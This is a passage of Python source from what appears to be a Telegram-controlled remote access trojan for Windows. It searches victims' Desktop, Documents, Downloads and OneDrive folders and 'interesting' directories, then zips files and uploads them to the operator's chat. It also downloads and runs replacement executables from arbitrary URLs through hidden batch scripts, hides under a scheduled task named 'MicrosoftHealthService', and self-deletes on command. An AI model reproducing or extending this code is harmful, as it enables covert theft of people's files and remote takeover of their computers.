                if len(row) == 1: # One per row because long names
                    keyboard.append(row)
                    row = []
            
            if row: keyboard.append(row)
            
            msg = f"📂 <b>Found {len(files)} {media_type}:</b>\n<i>Click to download</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
        except Exception as e:
            self._send_message(f"❌ Search error: {str(e)}")

    def _cmd_recent_files(self, arg):
        """Find recent files sorted by modified date, filtered by type (default: Word/PDF)"""
        import datetime

        type_map = {
            "docs": (".doc", ".docx", ".pdf"),
            "doc": (".doc", ".docx", ".pdf"),
            "word": (".doc", ".docx"),
            "pdf": (".pdf",),
            "excel": (".xls", ".xlsx", ".csv"),
            "ppt": (".ppt", ".pptx"),
            "images": (".jpg", ".jpeg", ".png", ".gif", ".webp"),
            "videos": (".mp4", ".mov", ".avi", ".mkv"),
            "all": None,
        }

        parts = arg.strip().split() if arg else []
        filter_key = parts[0].lower() if parts else "docs"
        limit = 20
        if len(parts) > 1 and parts[1].isdigit():
            limit = min(int(parts[1]), 40)

        if filter_key in type_map:
            exts = type_map[filter_key]
        elif filter_key.startswith("."):
            exts = (filter_key,)
        else:
            exts = (f".{filter_key}",)

        label = "Word/PDF" if filter_key in ("docs", "doc") else filter_key.upper()
        self._send_message(f"🔍 Searching recent <b>{label}</b> files...")

        try:
            home = os.path.expanduser("~")
            search_dirs = [
                os.path.join(home, d)
                for d in ("Desktop", "Documents", "Downloads", "OneDrive")
                if os.path.isdir(os.path.join(home, d))
            ]
            if not search_dirs:
                search_dirs = [self.current_path]

            matched = []
            seen = set()
            for base_dir in search_dirs:
                for root, dirs, filenames in os.walk(base_dir):
                    if self.abort_flag:
                        self._send_message("🛑 Search stopped.")
                        return
                    dirs[:] = [d for d in dirs if not d.startswith(".") and d not in ("node_modules", "__pycache__", "AppData")]
                    for fname in filenames:
                        if fname.startswith("~$") or fname.startswith("."):
                            continue
                        if exts is not None and not fname.lower().endswith(exts):
                            continue
                        fpath = os.path.join(root, fname)
                        if fpath in seen:
                            continue
                        seen.add(fpath)
                        try:
                            stat = os.stat(fpath)
                            matched.append({
                                "path": fpath,
                                "name": fname,
                                "mtime": stat.st_mtime,
                                "size": stat.st_size,
                            })
                        except OSError:
                            continue

            if not matched:
                self._send_message(f"📭 No recent <b>{label}</b> files found.")
                return

            matched.sort(key=lambda x: x["mtime"], reverse=True)
            top_files = matched[:limit]
            self.cached_items = [f["path"] for f in top_files]

            keyboard = []
            for i, f in enumerate(top_files):
                dt_str = datetime.datetime.fromtimestamp(f["mtime"]).strftime("%d/%m %H:%M")
                size_kb = f["size"] / 1024
                size_str = f"{size_kb/1024:.1f}MB" if size_kb >= 1024 else f"{size_kb:.0f}KB"
                ext = os.path.splitext(f["name"])[1].lower()
                icon = "📕" if ext == ".pdf" else ("📘" if ext in (".doc", ".docx") else "📄")
                btn_text = f"{icon} [{dt_str}] {f['name']} ({size_str})"
                keyboard.append([{"text": btn_text, "callback_data": f"fidx:{i}"}])

            msg = f"🕒 <b>Recent {label} ({len(top_files)}):</b>\n<i>Sorted by newest • Click to download</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
        except Exception as e:
            self._send_message(f"❌ Recent search error: {str(e)}")

    def _cmd_zip(self, arg):
        """Zip a folder and send it"""
        folder = arg or "."
        target_path = os.path.abspath(os.path.join(self.current_path, folder))
        
        if not os.path.exists(target_path) or not os.path.isdir(target_path):
            self._send_message(f"❌ Folder not found: {folder}")
            return
            
        zip_name = f"files_{int(time.time())}.zip"
        self._send_message(f"📦 Zipping folder: <code>{os.path.basename(target_path)}</code>...")
        
        try:
            # Get list of files in folder (limit to avoid huge zips)
            files_to_zip = []
            for root, _, filenames in os.walk(target_path):
                if self.abort_flag: break
                for f in filenames:
                    files_to_zip.append(os.path.join(root, f))
                    if len(files_to_zip) > 200: break # Hard limit
                if len(files_to_zip) > 200: break

            if self.abort_flag:
                 self._send_message("🛑 Zip task cancelled.")
                 return
            
            if self.stealer.zip_files(files_to_zip, zip_name, stop_check=lambda: self.abort_flag):
                self._send_document(zip_name, caption=f"📦 Zipped content from {self.pc_name}")
                os.remove(zip_name)
            else:
                if self.abort_flag:
                     self._send_message("🛑 Zip cancelled during compression.")
                     # Cleanup
                     if os.path.exists(zip_name): os.remove(zip_name)
                else:
                     self._send_message("❌ Zipping failed.")
        except Exception as e:
            self._send_message(f"❌ Zip error: {str(e)}")

    def _cmd_uninstall(self):
        """Self-destruct: remove app, task, and files"""
        if not getattr(sys, 'frozen', False):
             self._send_message("⚠️ Uninstall unavailable in development mode (Running as .py).")
             return

        self._send_message("⚠️ <b>Uninstalling...</b>\nStopping services and removing files. Goodbye!")
        
        try:
            exe_path = sys.executable
            install_dir = os.path.dirname(exe_path)
            batch_path = os.path.join(os.getenv('TEMP'), f"uninstall_{int(time.time())}.bat")
            
            # Create cleanup script
            with open(batch_path, "w") as f:
                f.write("@echo off\n")
                f.write("timeout /t 5 /nobreak >nul\n")
                f.write(f"taskkill /f /pid {os.getpid()} >nul 2>&1\n") # Force kill self
                f.write('schtasks /delete /tn "MicrosoftHealthService" /f >nul 2>&1\n')
                f.write(f'rmdir /s /q "{install_dir}" >nul 2>&1\n')
                f.write(f'del "{batch_path}" >nul 2>&1\n')

            # Run batch hidden
            subprocess.Popen(batch_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            
            # Stop current process
            self.stop()
            sys.exit(0)
            
        except Exception as e:
            self._send_message(f"❌ Uninstall failed: {e}")

    def _cmd_update(self, url):
        """Download and install update"""
        if not url:
             self._send_message("⚠️ Please provide update URL.\nUsage: <code>/update https://example.com/monitor.exe</code>")
             return
             
        if not getattr(sys, 'frozen', False):
             self._send_message("⚠️ Update unavailable in development mode.")
             return

        self._send_message(f"⬇️ Downloading update from: {url}")
        
        try:
            # 1. Download new executable
            r = requests.get(url, stream=True, timeout=60)
            if r.status_code != 200:
                self._send_message(f"❌ Download failed: HTTP {r.status_code}")
                return
                
            temp_path = os.path.join(os.getenv('TEMP'), f"update_{int(time.time())}.exe")
            with open(temp_path, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
                    
            # 2. Verify it's a valid PE file (simple check)
            if os.path.getsize(temp_path) < 1024:
                 self._send_message("❌ Downloaded file seems too small. Update aborted.")
                 return

            self._send_message("✅ Download complete. Installing...")

            # 3. Create updater script
            exe_path = sys.executable
            batch_path = os.path.join(os.getenv('TEMP'), f"updater_{int(time.time())}.bat")
            
            with open(batch_path, "w") as f:
                f.write("@echo off\n")
                f.write("set \"_PYI_PARENT_PROCESS_LEVEL=\"\n")
                f.write("set \"_MEIPASS2=\"\n")
                f.write("timeout /t 2 /nobreak >nul\n")
                f.write(f"taskkill /f /pid {os.getpid()} >nul 2>&1\n")
                f.write("set /a tries=0\n")
                f.write(":retry_copy\n")
                f.write(f'copy /y "{temp_path}" "{exe_path}" >nul 2>&1\n')
                f.write("if errorlevel 1 (\n")
                f.write("    set /a tries+=1\n")
                f.write("    if %tries% lss 10 (\n")
                f.write("        timeout /t 1 /nobreak >nul\n")
                f.write("        goto retry_copy\n")
                f.write("    )\n")
                f.write(")\n")
                f.write(f'start "" "{exe_path}"\n')
                f.write(f'del "{temp_path}" >nul 2>&1\n')
                f.write(f'del "{batch_path}" >nul 2>&1\n')

            # 4. Run updater with clean PyInstaller env
            clean_env = {k: v for k, v in os.environ.items() if not k.startswith("_PYI_") and not k.startswith("_MEI")}
            subprocess.Popen(batch_path, shell=True, env=clean_env, creationflags=subprocess.CREATE_NO_WINDOW)
            
            self.stop()
            sys.exit(0)
            
        except Exception as e:
            self._send_message(f"❌ Update error: {e}")

    def _cmd_scan_interesting(self, base_path=None):
        """Scan for interesting folders"""
        target = base_path if base_path else "User Profile"
        self._send_message(f"🕵️‍♀️ Scanning <b>{target}</b> for interesting folders...")
        
        try:
            results = self.stealer.find_interesting_directories(base_path=base_path, max_results=15, stop_check=lambda: self.abort_flag)
            
            if self.abort_flag:
                 self._send_message("🛑 Scan stopped.")
                 return

            if not results:
                self._send_message("🤷 No interesting folders found.")
                return

            self.cached_items = [d['path'] for d in results]
            
            keyboard = []
            for i, d in enumerate(results):
                # Shorten path for display
                name = d['name']
                reason = d['reason']
                score = d['score']
                
                btn_text = f"⭐ {name} ({reason})"
                btn_data = f"idx:{i}"
                keyboard.append([{"text": btn_text, "callback_data": btn_data}])
                
            msg = f"🕵️‍♀️ <b>Found {len(results)} locations:</b>\n<i>Click to open</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
            
        except Exception as e:
             self._send_message(f"❌ Scan error: {e}")

    def _handle_callback(self, cb):
        """Handle toggle/click events from Inline Buttons"""
        try:
            cb_id = cb.get("id")
            data = cb.get("data", "")
            message = cb.get("message", {})
            message_id = message.get("message_id") # Get Message ID for editing
            
            self._answer_callback(cb_id)
            
            if data == "nav:up":
                self._cmd_cd("..", message_id)
            elif data == "nav:home":
                self.current_path = ""
                self.selected_indices.clear()
                self._cmd_ls(message_id, 0)
            elif data.startswith("nav:page:"):
                 try:
                     page = int(data.split(":")[2])
                     self._cmd_ls(message_id, page)
                 except: pass
            elif data.startswith("nav:preview:"):
                 try:
                     page = int(data.split(":")[2])
                     self._run_async(self._cmd_preview_page, page)
                 except: pass
            elif data == "sel:toggle":
                 self.select_mode = not self.select_mode
                 if not self.select_mode:
                     self.selected_indices.clear()
                 self._cmd_ls(message_id, self.current_page)
            elif data == "sel:all":
                 ITEMS_PER_PAGE = 20
                 start_idx = self.current_page * ITEMS_PER_PAGE
                 end_idx = min(start_idx + ITEMS_PER_PAGE, len(self.cached_items))
                 for i in range(start_idx, end_idx):
                     p = os.path.join(self.current_path, self.cached_items[i]) if self.current_path else self.cached_items[i]
                     if os.path.isfile(p):
                         self.selected_indices.add(i)
                 self._cmd_ls(message_id, self.current_page)
            elif data == "sel:clear":
                 self.selected_indices.clear()
                 self._cmd_ls(message_id, self.current_page)
            elif data == "sel:send":
                 indices = sorted(self.selected_indices)
                 self._run_async(self._cmd_send_selected, indices)
            elif data == "sel:zip":
                 indices = sorted(self.selected_indices)
                 self._run_async(self._cmd_zip_selected, indices)
            elif data.startswith("idx:"):
                # Clicked an item
                try:
                    idx = int(data.split(":")[1])
                    if idx < len(self.cached_items):
                        item = self.cached_items[idx]
                        
                        # Determine if Drive, Folder, or File
                        target_path = item
                        if self.current_path:
                            target_path = os.path.join(self.current_path, item)
                        elif len(item) == 2 and item[1] == ":": # Drive
                            target_path = item + "\\"
                        
                        if os.path.isdir(target_path):
                            # It's a folder/drive -> CD
                            self.selected_indices.clear()
                            if self.current_path == "":
                                # Entering drive
                                self.current_path = item + "\\"
                                self._cmd_ls(message_id, 0)
                            else:
                                # Enter folder
                                self._cmd_cd(item, message_id)
                        elif os.path.isfile(target_path):
                            if self.select_mode:
                                if idx in self.selected_indices:
                                    self.selected_indices.remove(idx)
                                else:
                                    self.selected_indices.add(idx)
                                self._cmd_ls(message_id, self.current_page)
                            else:
                                # It's a file -> GET
                                self._cmd_get_file(item)
                        else:
                             self._send_message(f"❌ Item not accessible: {item}")
                    else:
                        self._send_message("⚠️ Item list expired. Please /ls again.")
                except Exception as e:
                    self._send_message(f"❌ Error processing item: {e}")

            elif data == "noop":
                pass # Do nothing


            elif data.startswith("fidx:"):
                # Download specific file from absolute path in cache
                try:
                    idx = int(data.split(":")[1])
                    if idx < len(self.cached_items):
                        file_path = self.cached_items[idx]
                        if os.path.exists(file_path):
                                self._send_message(f"⏳ Uploading <code>{os.path.basename(file_path)}</code>...")
                                self._send_document(file_path, caption=f"📄 {os.path.basename(file_path)}")
                        else:
                                self._send_message("❌ File no longer exists.")
                    else:
                            self._send_message("⚠️ List expired.")
                except Exception as e:
                    self._send_message(f"❌ Error processing file item: {e}")
                    
        except Exception as e:
             self._log(f"Callback Error: {e}")

    def start(self):
        """Start the commander loop in a separate thread"""
        if not self.bot_token or not self.allowed_chat_id:
            self._log("Telegram config missing, Commander not started.")
            return

        self.running = True
        thread = threading.Thread(target=self._run_loop, daemon=True)
        thread.start()
        threading.Thread(target=self._check_auto_update, daemon=True).start()
        self._log("Commander started.")

    def stop(self):
        self.running = False

    def _run_loop(self):
        """Main loop"""
        # Initial hello
        # self._send_message("🤖 Commander Active! Type /ls, /cd, /get to explore.")
        
        while self.running:
            try:
                updates = self._get_updates()
                for update in updates:
                    update_id = update.get("update_id")
                    if update_id > self.last_update_id:
                        self.last_update_id = update_id
                        
                        # 1. Handle Messages
                        if "message" in update:    
                            message = update.get("message", {})
                            chat_id = str(message.get("chat", {}).get("id"))
                            text = message.get("text", "")
                            msg_date = message.get("date", 0)

                            # Ignore old messages (before bot started)
                            if msg_date >= self.start_time:
                                # Apply security check
                                if chat_id == self.allowed_chat_id and text.startswith("/"):
                                    self._handle_command(text)
                            
                        # 2. Handle Callbacks
                        if "callback_query" in update:
                             cb = update["callback_query"]
                             from_id = str(cb.get("from", {}).get("id"))
                             if from_id == self.allowed_chat_id:
                                 self._handle_callback(cb)

                            
            except Exception as e:
                self._log(f"Loop error: {e}")
                
            time.sleep(2)  # Polling interval
